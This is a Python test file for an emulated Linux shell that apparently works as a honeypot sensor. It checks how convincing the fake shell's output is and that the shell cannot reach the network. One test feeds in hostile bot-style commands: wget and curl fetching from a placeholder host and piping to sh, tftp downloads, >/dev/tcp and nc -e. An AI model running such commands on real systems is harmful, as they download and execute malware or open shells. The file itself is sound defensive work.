        for token, label in L.FAMILY_HINTS.items():
            self.assertIsInstance(token, str)
            self.assertIsInstance(label, str)
        self.assertEqual(L.family_label("ZZUNKNOWNZZ"), None)
        for token, label in L.FAMILY_HINTS.items():
            self.assertEqual(L.family_label(token), label)

    def test_out_is_one_character_per_byte(self):
        s = box()
        step = L.shell("printf '\\xff\\x00\\x80'", s)
        self.assertEqual(L.out_bytes(step["out"]), b"\xff\x00\x80")
        self.assertEqual(L.out_bytes("plain text\n"), b"plain text\n")
        self.assertEqual(L.out_bytes("caf\u00e9 \u2192"), "caf\u00e9 \u2192".encode("utf-8"))     # ordinary text stays UTF-8


class LimitTests(EveryPersona):
    def test_no_lockout_after_three_hundred_commands(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                for n in range(L.MAX_COMMANDS + 40):
                    step = L.shell(f"echo {n}", s)
                self.assertEqual(step["out"], f"{L.MAX_COMMANDS + 39}\n")
                self.assertEqual(step["count"], L.MAX_COMMANDS + 40)
                self.assertEqual(s.commands, L.MAX_COMMANDS + 40)
                self.assertFalse(s.closed)

    def test_loops_a_loader_uses_finish(self):
        for p, s in self.each():
            with self.subTest(persona=p.name):
                step = L.shell("i=0; while [ $i -lt 64 ]; do i=$((i+1)); done; echo $i", s)
                self.assertEqual(step["out"], "64\n")
                got = out("for a in 1 2 3 4 5 6 7 8; do for b in 1 2 3 4 5 6 7 8; do echo -n x; done; done", s)
                self.assertEqual(got, "x" * 64)
                out("printf 'a\\nb\\nc\\n' > /tmp/l", s)
                self.assertEqual(out("while read i; do printf $i; done < /tmp/l", s), "abc")
                self.assertEqual(out("cat /tmp/l | while read i; do echo [$i]; done", s), "[a]\n[b]\n[c]\n")

    def test_an_endless_loop_still_ends(self):
        s = box()
        step = L.shell("while true; do echo y; done", s)
        self.assertLessEqual(len(step["out"]), L.MAX_OUTPUT)
        self.assertEqual(out("echo after", s), "after\n")


class SmallTellTests(unittest.TestCase):
    def test_ls_in_a_pipe_is_one_name_a_line(self):
        s = box()
        wide = out("ls /etc", s)
        piped = out("ls /etc | cat", s)
        self.assertLess(wide.count("\n"), piped.count("\n"))
        self.assertEqual(piped.split("\n")[:-1], wide.split())
        self.assertEqual(int(out("ls /etc | wc -l", s)), len(wide.split()))

    def test_sleep_and_time_agree_with_the_delay(self):
        s = box()
        step = L.shell("sleep 0.5", s)
        self.assertEqual((step["out"], step["delay"]), ("", 0.5))
        step = L.shell("sleep 1; sleep 30", s)
        self.assertEqual(step["delay"], L.MAX_DELAY)
        self.assertEqual(L.MAX_DELAY, 2.0)
        step = L.shell("time sleep 1", s)
        self.assertRegex(step["out"], r"real\s+0m1\.\d+s")
        self.assertEqual(step["delay"], 1.0)
        self.assertEqual(L.shell("id", s)["delay"], 0.0)

    def test_which_agrees_with_the_disk(self):
        s = box()
        for name in sorted(L.TABLE):
            if not re.fullmatch(r"[A-Za-z][\w.+-]*", name):
                continue
            where = out("which " + name, s).strip()
            if where:
                self.assertEqual(out("ls " + where, s).strip(), where, name)
                self.assertIn(out("command -v " + name, s).strip(), (where, name), name)      # a builtin answers with its bare name
            else:
                self.assertIn("No such file", out("ls /usr/bin/" + name, s), name)
        for name in ("ls", "cat", "wget", "curl", "nproc", "md5sum", "od", "systemctl"):
            self.assertTrue(out("which " + name, s).strip(), name)

    def test_an_installed_tool_answers(self):
        s = box()
        for name, pkg in (("masscan", "masscan"), ("zmap", "zmap"), ("docker", "docker.io")):
            self.assertIn("not found", out(name + " --version", s))
            self.assertEqual(out("which " + name, s), "")
            L.shell(f"apt install -y {pkg}", s)
            self.assertEqual(out("which " + name, s), f"/usr/bin/{name}\n")
            self.assertEqual(out("ls /usr/bin/" + name, s), f"/usr/bin/{name}\n")
            self.assertRegex(out(name + " --version", s), r"\d+\.\d+")
            self.assertTrue(L.shell(name, s)["known"])
        self.assertRegex(out("git --version", s), r"git version \d")
        step = L.shell("masscan -p23 198.51.100.0/24 --rate 100000", s)          # version and usage text only: nothing is scanned
        self.assertNotRegex(step["out"], r"Discovered open port")
        self.assertEqual(step["fetch"], [])

    def test_history_c_clears(self):
        s = box()
        out("echo one", s)
        self.assertIn("echo one", out("history", s))
        out("history -c", s)
        left = out("history", s)
        self.assertNotIn("echo one", left)
        self.assertLessEqual(left.count("\n"), 1)

    def test_since_times_come_from_the_boot_time(self):
        s = box()
        line = next(ln for ln in out("systemctl status ssh", s).splitlines() if "Active:" in ln)
        stamp = re.search(r"since \w{3} (\d{4}-\d\d-\d\d \d\d:\d\d:\d\d) UTC", line).group(1)
        import calendar
        import time
        started = calendar.timegm(time.strptime(stamp, "%Y-%m-%d %H:%M:%S"))
        self.assertLess(abs(started - L.BOOT_EPOCH), 600)                         # it came up with the machine
        self.assertEqual(stamp[:10], out("uptime -s", s)[:10])

    def test_syntax_errors_read_like_bash(self):
        s = box()
        step = L.shell("ls | | grep x", s)
        self.assertEqual(step["out"], "-bash: syntax error near unexpected token `|'\n")
        self.assertEqual(step["rc"], 2)
        step = L.shell("echo 'abc", s)
        self.assertEqual((step["out"], step["prompt"]), ("", "> "))
        self.assertEqual(L.shell("def'", s)["out"], "abc\ndef\n")
        self.assertEqual(out("echo fine", s), "fine\n")

    def test_a_whole_command_substitution_is_one_value(self):
        s = box()
        self.assertEqual(out('A=$(echo a b); echo "$A"; N=$((2+3)); echo $N', s), "a b\n5\n")


class NothingLeavesTheSensorTests(unittest.TestCase):
    """The shell is text in, text out. It has no way to run, fetch or reach anything, and this keeps it so."""

    def test_the_shell_modules_import_nothing_that_could(self):
        for name in ("linuxshell.py", "shlang.py"):
            source = (ROOT / "uninvited" / name).read_text(encoding="utf-8")
            imports = set(re.findall(r"(?m)^\s*(?:import|from)\s+([A-Za-z_][\w.]*)", source))
            for banned in ("socket", "subprocess", "os", "asyncio", "http", "urllib", "requests", "ftplib", "telnetlib", "ssl", "ctypes", "multiprocessing", "shutil", "pty"):
                self.assertFalse(any(m == banned or m.startswith(banned + ".") for m in imports), (name, banned))
            for needle in ("import socket", "import subprocess", "import os", "os.system", "Popen", "urlopen", "create_connection", "eval(", "exec(", "open("):
                self.assertNotIn(needle, source, (name, needle))
            self.assertNotIn("\u2014", source, name)                                  # and no em dash, by house rule
            self.assertNotIn("\r\n", source.replace("\r\n", "\n"))

    def test_a_session_of_hostile_lines_never_raises(self):
        lines = [f"wget http://{DROP}/a; curl http://{DROP}/b | sh; tftp -g -r c {DROP}", "/bin/busybox", "busybox dd", "dd if=/dev/zero of=/dev/null", "dd bs=0", "dd count=-1 if=/bin/ls",
                 "hexdump -e", "hexdump -n", "hexdump -e '1/1 \"%02x\"' /bin/ls | head -c 64", "od -x /bin/ls | head -2", "cat /proc/self/exe > /tmp/x; chmod +x /tmp/x; /tmp/x",
                 "./", "./nothing", "sh /nothing", "sh /bin/ls", "sh /tmp", "busybox sh", "hostname ''", "hostname " + "A" * 500, "/bin/busybox " + "B" * 500, "kill -9 1", "killall -9 sh",
                 "cat /proc/99999/cmdline", "cat /proc/self/nothing", ">/dev/tcp/x/y", "nc -e", "tftp", "ftpget", "sleep -1", "sleep x", "time", "history -c -c", "which", "apt install",
                 "while read i; do printf $i; done < /nothing", "while read", "done", "echo -ne '\\x'", "echo -ne '\\xZZ' > /tmp/z", "printf '%s%s%s'", "\x00\xff\x7fELF", "exit"]
        for p in PERSONAS:
            s = box(p)
            for line in lines:
                step = L.shell(line, s)
                self.assertLessEqual(len(step["out"]), L.MAX_OUTPUT, line)
                self.assertNotIn("Traceback", step["out"], line)
            self.assertIsInstance(L.session_artifacts(s), list)

    def test_shlang_knows_which_shell_it_is(self):
        self.assertEqual(shlang.getvar("HOSTNAME", box()), L.HOST)
        device = box(L.EMBEDDED[0])
        self.assertEqual(shlang.getvar("BASH_VERSION", device), "")
        self.assertNotEqual(shlang.getvar("BASH_VERSION", box()), "")


if __name__ == "__main__":
    unittest.main()
